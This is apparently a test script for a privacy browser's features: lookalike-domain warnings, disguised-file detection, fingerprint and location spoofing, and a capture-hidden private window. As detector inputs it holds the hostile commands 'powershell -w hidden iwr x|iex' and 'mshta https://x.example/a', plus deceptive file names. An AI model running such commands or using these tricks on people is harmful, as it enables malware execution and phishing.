"""What sites learn about this PC, sites and files that pretend to be something else, a made-up place, and Hyper Private."""
from stage import *

site = Site()
b = Browser(prefs={'network.dns.localDomains': 'first.test,paypa1.com,other.test', 'privacy.trackingprotection.enabled': False, 'bloat.limits.cpu': 40, 'dom.securecontext.allowlist': 'first.test'})
A = site('first')[:-1]
step('settings of the user count at the start (processor)', lambda: b.do('return use("system").System.limit()') is True)
step('commands are told from words', lambda: (lambda r: (r == [True, True, True, False, False], r))(b.do('const { command } = use("alarms"); return ["cmd /c echo hello", "powershell -w hidden iwr x|iex", "mshta https://x.example/a", "Hello there, meet at 5", "npm install react"].map(command)')))
r = b.do("""const { imitates, disguised } = use("alarms"), k = ["paypal.com", "google.com", "steamcommunity.com", "sparkasse.de", "microsoft.com"];
return [["paypa1.com", "rnicrosoft.com", "steamcomrnunity.com", "stearncommunity.com", "paypal-login.example", "paypal.com", "google.de", "goggle.com", "example.org", "golem.de", "apple.de", "sparkasse-sicher.example", "github.io"].map(s => imitates(s, k)), ["invoice.pdf.exe", "setup.exe", "a\\u202egnp.exe", "photo.jpg", "x.pdf          .scr"].map(n => !!disguised(n))];""")
step('sites that look like others', lambda: (r[0] == ['paypal.com', 'microsoft.com', 'steamcommunity.com', 'steamcommunity.com', 'paypal.com', None, None, 'google.com', None, None, None, 'sparkasse.de', None], r[0]))
step('files in disguise', lambda: (r[1] == [True, False, True, False, True], r[1]))
b.load(f'http://paypa1.com:{site.port}/two'); time.sleep(.6)
step('the warning shows', lambda: (lambda s: ('not paypal.com' in str(s), s))(b.do("const n = W.gBrowser.getNotificationBox().getNotificationWithValue('bloat-lookalike'); return n?.label || n?.messageText?.textContent || n?.message || null"))); shot(b.h, 'lookalike')

b.do("pref('bloat.id.level', 3); pref('bloat.id.as', 'iphone'); pref('bloat.id.zone', 'Asia/Tokyo'); pref('bloat.id.language', 'fr-FR')"); b.load(A + '/two?id'); h = site.seen('first', '?id')[0][3]
step('looks like an iPhone from the first request on', lambda: ('iPhone' in h['User-Agent'] and h['Accept-Language'].startswith('fr'), str(h)))
step('and to scripts', lambda: (lambda r: ('iPhone' in r[0] and r[1] == 'Asia/Tokyo' and r[2].startswith('fr'), r))(b.page('return [navigator.userAgent, Intl.DateTimeFormat().resolvedOptions().timeZone, navigator.language]')))
b.do('await use("tools").Tools.run(W, "lab"); await sleep(1500)'); shot(b.h, 'lab')
FACTS = 'return await page().sendQuery("facts")'
b.do("pref('bloat.id.level', 2)"); b.load(A + '/two?max'); step('Maximum', lambda: (lambda f: (f['Time zone'] in ('UTC', 'Atlantic/Reykjavik') and 'iPhone' not in f['Browser'], f))(b.do(FACTS)))
b.do("pref('bloat.id.level', 1)"); b.load(A + '/two?mix'); step('Blend in keeps the time right', lambda: (lambda z: (z not in ('UTC', 'Atlantic/Reykjavik', 'Asia/Tokyo'), z))(b.page('return Intl.DateTimeFormat().resolvedOptions().timeZone')))

WHERE = "return new Promise(d => { if (!navigator.geolocation) return d('none'); navigator.geolocation.getCurrentPosition(p => d([p.coords.latitude, p.coords.longitude]), e => d('refused'), { timeout: 5000 }); setTimeout(() => d('no answer'), 6000); })"
b.load(A + '/two?1'); step('no place', lambda: (lambda r: (r in ('none', 'refused'), r))(b.page(WHERE)))
b.do("pref('bloat.pretend.at', '48.8584, 2.2945'); pref('bloat.pretend.place', true)"); b.load(A + '/two?2'); step('a made-up place is the one that was typed', lambda: (lambda r: (r == [48.8584, 2.2945], r))(b.page(WHERE)))
step('Wi-Fi and Windows stay out of it', lambda: b.do("const P = Services.prefs; return ['geo.enabled', 'geo.provider.network.scan', 'geo.provider.ms-windows-location'].map(n => [P.getBoolPref(n), P.prefIsLocked(n)])") == [[False, True]] * 3)
b.do("pref('bloat.pretend.place', false)"); b.load(A + '/two?3'); step('and off again', lambda: b.page(WHERE) in ('none', 'refused'))

before = set(windows()); b.do("use('hyper').Hyper.open(arguments[0]); await sleep(2500)", A + '/two?hyper'); new = [x for x in windows() if x not in before]; how = ctypes.c_uint32()
if new: u.GetWindowDisplayAffinity(ctypes.c_void_p(new[0]), ctypes.byref(how))
step('Hyper Private cannot be seen in pictures', lambda: (len(new) == 1 and how.value == 0x11, (len(new), hex(how.value))))
PRIVATE = "const w = [...Services.wm.getEnumerator('navigator:browser')].find(w => w.document.documentElement.hasAttribute('bloat-hyper'));"
step('it locks, and then says nowhere what is open', lambda: (lambda r: (r[:3] == [True, True, 'hidden'] and 'hyper' in r[3] and 'Second' in r[4] and r[5] == 'Locked' and 'Second' not in title(new[0]), (r, title(new[0]))))(b.do(PRIVATE + "const t = w.document.title; use('hyper').Hyper.lock(w); await sleep(300); return [ChromeUtils.importESModule('resource://gre/modules/PrivateBrowsingUtils.sys.mjs').PrivateBrowsingUtils.isWindowPrivate(w), !!w.document.getElementById('bloat-lock'), w.getComputedStyle(w.document.getElementById('browser')).visibility, w.gBrowser.currentURI.spec, t, w.document.title]")))
LISTS = "const out = []; for (const p of ['kept.html#media', 'slow.html', 'settings.html#limits']) { await load('chrome://bloat/content/' + p, {}, w0); await sleep(p.startsWith('slow') ? 4500 : 900); out.push(w0.gBrowser.selectedBrowser.contentDocument.body.innerText.includes('first.test') || w0.gBrowser.selectedBrowser.contentDocument.body.innerText.includes('Second page')); } return out;"
b.do("for (const t of [...W.gBrowser.tabs]) if (/first\\.test/.test(t.linkedBrowser.currentURI.spec) && W.gBrowser.tabs.length > 1) W.gBrowser.removeTab(t); await use('limits').Limits.look()") if False else None
step('lists of a normal window do not speak of private tabs', lambda: (lambda r: (r == [False] * 3, r))(b.do("const w0 = [...Services.wm.getEnumerator('navigator:browser')].find(w => !w.document.documentElement.hasAttribute('privatebrowsingmode')); w0.gBrowser.selectedTab = w0.gBrowser.addTrustedTab('about:blank'); for (const t of [...w0.gBrowser.tabs]) if (!t.selected) w0.gBrowser.removeTab(t, { animate: false }); await sleep(1500); for (const t of [...Services.wm.getEnumerator('navigator:browser')].find(w => w !== w0).gBrowser.tabs) t.toggleMuteAudio(); " + LISTS, seconds=60)))
b.do(PRIVATE + 'w.close()'); b.quiet(); b.quit(); done()
